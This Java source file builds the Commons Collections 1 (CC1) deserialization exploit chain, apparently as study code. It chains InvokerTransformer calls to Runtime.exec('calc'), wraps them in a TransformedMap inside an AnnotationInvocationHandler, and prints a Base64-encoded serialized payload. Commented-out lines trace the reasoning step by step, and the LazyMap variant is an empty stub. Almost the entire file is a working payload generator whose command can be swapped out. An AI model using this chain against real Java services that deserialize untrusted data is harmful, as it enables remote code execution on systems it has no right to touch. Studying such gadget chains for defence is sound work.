package CC1;

import org.apache.commons.collections.Transformer;
import org.apache.commons.collections.functors.ChainedTransformer;
import org.apache.commons.collections.functors.ConstantTransformer;
import org.apache.commons.collections.functors.InvokerTransformer;
import org.apache.commons.collections.map.TransformedMap;

import java.io.FileInputStream;
import java.io.FileOutputStream;
import java.io.ObjectInputStream;
import java.io.ObjectOutputStream;
import java.lang.annotation.Target;
import java.lang.reflect.Constructor;
import java.lang.reflect.Method;
import java.util.HashMap;
import java.util.Map;
import utils.Deserializer;
import utils.Serializer;
import org.apache.commons.codec.binary.Base64;

public class CC1 {
    public static void CC1_TransformedMap() throws Exception{

//        Class r = Runtime.class;
//        Method getRuntimeMethod = r.getMethod("getRuntime",null);
//        Runtime runtime = (Runtime)getRuntimeMethod.invoke(null, null);
//        Method execMethod = r.getMethod("exec",String.class);
//        execMethod.invoke(runtime,"calc");

/*        //Method getRuntimeMethod = r.getMethod("getRuntime",null);
        Method getRuntimeMethod =(Method)new InvokerTransformer("getMethod", new Class[]{String.class,Class[].class}, new Object[]{"getRuntime",null}).transform(Runtime.class);
        //Runtime runtime = (Runtime)getRuntimeMethod.invoke(null, null);
        Runtime runtime = (Runtime)new InvokerTransformer("invoke",new Class[]{Object.class,Object[].class},new Object[]{null,null}).transform(getRuntimeMethod);
        //Method execMethod = r.getMethod("exec",String.class);
        //execMethod.invoke(runtime,"calc");
        Method execMethod =(Method)new InvokerTransformer("exec", new Class[]{String.class}, new Object[]{"calc"}).transform(runtime);*/

        Transformer[] transformers = new Transformer[]{
                new ConstantTransformer(Runtime.class),
                new InvokerTransformer("getMethod", new Class[]{String.class, Class[].class}, new Object[]{"getRuntime", null}),
                new InvokerTransformer("invoke", new Class[]{Object.class, Object[].class}, new Object[]{null, null}),
                new InvokerTransformer("exec", new Class[]{String.class}, new Object[]{"calc"})
        };
        ChainedTransformer chainedTransformer = new ChainedTransformer(transformers);

//        chainedTransformer.transform(Runtime.class);

        HashMap<Object, Object> hashMap = new HashMap<>();
        hashMap.put("value","111");
        Map<Object, Object> transformedMap = (TransformedMap) TransformedMap.decorate(hashMap, null, chainedTransformer);

//        for(Map.Entry<Object, Object> entry : transformedMap.entrySet()){
//            entry.setValue(Runtime.class);
//        }
        Class<?> aClass = Class.forName("sun.reflect.annotation.AnnotationInvocationHandler");
        Constructor declaredConstructor = aClass.getDeclaredConstructor(Class.class,Map.class);
        declaredConstructor.setAccessible(true);
        Object o = declaredConstructor.newInstance(Target.class, transformedMap);

        byte[] serialize = Serializer.serialize(o);
        String base64Encoded = Base64.encodeBase64String(serialize);
        System.out.println("Base64 Payload:\n" + base64Encoded);
        Object deserialize = Deserializer.deserialize(serialize);
        System.out.println(deserialize);
    }
    public static void CC1_LazyMap() throws Exception{


    }
    public static void main(String[] args) throws Exception {
        // 程序执行从这里开始
        CC1_TransformedMap();
//        Runtime.getRuntime().exec("calc");

    }
}
